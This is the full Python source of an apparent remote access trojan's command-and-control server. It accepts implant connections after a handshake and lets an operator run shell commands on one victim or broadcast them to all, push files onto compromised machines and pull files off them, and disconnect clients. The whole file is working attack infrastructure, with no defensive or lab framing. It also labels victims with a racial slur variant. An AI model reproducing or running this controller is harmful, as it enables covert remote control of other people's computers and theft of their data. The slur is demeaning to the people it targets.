import os
import socket
import struct
import threading
import time

PORT = 9178
SHAKER = "buuuuuuuhhhh"
SHAKETH = "buuuuhhh"
PING_INTERVAL = 5.0

clients = {}
clients_lock = threading.Lock()
next_client_id = 1
active_client_id = None


def send_packet(sock, prefix, payload_bytes, send_lock=None):
    total_len = len(prefix) + len(payload_bytes)
    header = struct.pack("!I", total_len)
    data = header + prefix + payload_bytes
    if send_lock:
        with send_lock:
            sock.sendall(data)
    else:
        sock.sendall(data)


def recv_exact(sock, num_bytes):
    chunks = []
    bytes_received = 0
    while bytes_received < num_bytes:
        chunk = sock.recv(min(num_bytes - bytes_received, 4096))
        if not chunk:
            return None
        chunks.append(chunk)
        bytes_received += len(chunk)
    return b"".join(chunks)


def recv_packet(sock):
    header = recv_exact(sock, 4)
    if not header:
        return None
    packet_len = struct.unpack("!I", header)[0]
    return recv_exact(sock, packet_len)


def remove_client(cid):
    global active_client_id
    with clients_lock:
        client = clients.pop(cid, None)
        if client:
            try:
                client["conn"].close()
            except Exception:
                pass
        if active_client_id == cid:
            active_client_id = None
    print(f"Nikka #{cid} disconnected and removed.")


def ping_worker(cid, conn, send_lock, stop_event):
    while not stop_event.is_set():
        time.sleep(PING_INTERVAL)
        if stop_event.is_set():
            break
        try:
            send_packet(conn, b"PING", b"", send_lock=send_lock)
        except OSError:
            remove_client(cid)
            break


def accept_connections(master):
    global next_client_id
    while True:
        try:
            conn, addr = master.accept()
            conn.settimeout(5.0)

            handshake = conn.recv(1024).decode("utf-8", errors="ignore")
            if handshake != SHAKETH:
                conn.close()
                continue

            conn.sendall(SHAKER.encode("utf-8"))
            conn.settimeout(None)

            send_lock = threading.Lock()
            stop_event = threading.Event()

            with clients_lock:
                cid = next_client_id
                next_client_id += 1
                clients[cid] = {
                    "conn": conn,
                    "addr": addr,
                    "send_lock": send_lock,
                    "stop_event": stop_event,
                }

            threading.Thread(
                target=ping_worker,
                args=(cid, conn, send_lock, stop_event),
                daemon=True,
            ).start()

            print(f"\nNikka #{cid} connected from {addr[0]}:{addr[1]}")
        except OSError:
            break
        except Exception:
            try:
                conn.close()
            except Exception:
                pass


def interact_with_client(cid, client_info, command):
    conn = client_info["conn"]
    send_lock = client_info["send_lock"]
    try:
        if command.lower().startswith("upload "):
            _, filepath = command.split(" ", 1)
            if not os.path.exists(filepath):
                print(f"Local file not found: {filepath}")
                return

            filename = os.path.basename(filepath)
            with open(filepath, "rb") as f:
                file_data = f.read()

            fn_bytes = filename.encode("utf-8")
            meta = struct.pack("!H", len(fn_bytes)) + fn_bytes
            print(f"Uploading {filename} ({len(file_data)} bytes) to nikka #{cid}...")
            send_packet(conn, b"FILE", meta + file_data, send_lock=send_lock)

            response = recv_packet(conn)
            if not response:
                remove_client(cid)
                return
            print(response.decode("utf-8", errors="replace"))

        elif command.lower().startswith("download "):
            _, remote_path = command.split(" ", 1)
            print(f"Requesting download from nikka #{cid}: {remote_path}")
            send_packet(conn, b"DWNL", remote_path.encode("utf-8"), send_lock=send_lock)

            packet = recv_packet(conn)
            if not packet:
                remove_client(cid)
                return

            prefix = packet[:4]
            content = packet[4:]

            if prefix == b"ERR_":
                print(f"Remote Error: {content.decode('utf-8', errors='replace')}")
            elif prefix == b"FILE":
                fn_len = struct.unpack("!H", content[:2])[0]
                filename = content[2 : 2 + fn_len].decode("utf-8")
                file_data = content[2 + fn_len :]

                out_name = f"client{cid}_{filename}"
                with open(out_name, "wb") as f:
                    f.write(file_data)
                print(f"Download complete -> {out_name} ({len(file_data)} bytes)")

        else:
            send_packet(conn, b"CMD_", command.encode("utf-8"), send_lock=send_lock)
            while True:
                response = recv_packet(conn)
                if not response:
                    remove_client(cid)
                    return
                # Ignore unsolicited PONGs if they arrive while waiting on command output
                if len(response) >= 4 and response[:4] == b"PONG":
                    continue
                print(response.decode("utf-8", errors="replace"))
                break

    except (ConnectionResetError, BrokenPipeError, OSError) as e:
        print(f"Connection lost with nikka #{cid}: {e}")
        remove_client(cid)
    except Exception as e:
        print(f"Operation error on nikka #{cid}: {e}")


def start_master():
    global active_client_id
    master = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    master.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    master.bind(("", PORT))
    master.listen(10)

    print(f"Listening on port {PORT}. 'help' if you need help for some reason lmao")

    listener_thread = threading.Thread(target=accept_connections, args=(master,), daemon=True)
    listener_thread.start()

    try:
        while True:
            prompt = f"Shell [nikka #{active_client_id}]> " if active_client_id else "Shell [None]> "
            command = input(prompt).strip()
            if not command:
                continue

            cmd_lower = command.lower()

            if cmd_lower == "help":
                print("Local commands:")
                print("  list              - Show all connected clients")
                print("  select <id>       - Switch active target client")
                print("  broadcast <cmd>   - Run a command on all connected clients")
                print("  kill <id>         - Disconnect a specific client")
                print("  exit              - Shut down server and all connections")

            elif cmd_lower == "list":
                with clients_lock:
                    if not clients:
                        print("No active clients.")
                    else:
                        for cid, info in clients.items():
                            marker = "*" if cid == active_client_id else " "
                            print(f" {marker} ID: {cid} | Address: {info['addr'][0]}:{info['addr'][1]}")

            elif cmd_lower.startswith("select "):
                try:
                    target_id = int(command.split(" ", 1)[1])
                    with clients_lock:
                        if target_id in clients:
                            active_client_id = target_id
                            print(f"Switched active session to nikka #{active_client_id}")
                        else:
                            print(f"nikka #{target_id} not found.")
                except ValueError:
                    print("Usage: select <nikka_id>")

            elif cmd_lower.startswith("kill "):
                try:
                    target_id = int(command.split(" ", 1)[1])
                    with clients_lock:
                        client = clients.get(target_id)
                    if client:
                        client["stop_event"].set()
                        try:
                            send_packet(client["conn"], b"CMD_", b"exit", send_lock=client["send_lock"])
                        except Exception:
                            pass
                        remove_client(target_id)
                    else:
                        print(f"nikka #{target_id} not found.")
                except ValueError:
                    print("Usage: kill <nikka_id>")

            elif cmd_lower.startswith("broadcast "):
                b_cmd = command.split(" ", 1)[1]
                with clients_lock:
                    targets = list(clients.items())
                if not targets:
                    print("No clients connected.")
                    continue
                for cid, info in targets:
                    print(f"--- nikka #{cid} ---")
                    interact_with_client(cid, info, b_cmd)

            elif cmd_lower == "exit":
                with clients_lock:
                    targets = list(clients.items())
                for cid, info in targets:
                    info["stop_event"].set()
                    try:
                        send_packet(info["conn"], b"CMD_", b"exit", send_lock=info["send_lock"])
                        info["conn"].close()
                    except Exception:
                        pass
                break

            else:
                if active_client_id is None:
                    print("No client selected. Use 'list' and 'select <id>' first.")
                    continue
                with clients_lock:
                    client = clients.get(active_client_id)
                if not client:
                    print("Selected nikka is no longer connected.")
                    active_client_id = None
                    continue
                interact_with_client(active_client_id, client, command)

    except KeyboardInterrupt:
        print("\nShutting down...")
    finally:
        master.close()
        print("Server closed.")


if __name__ == "__main__":
    start_master()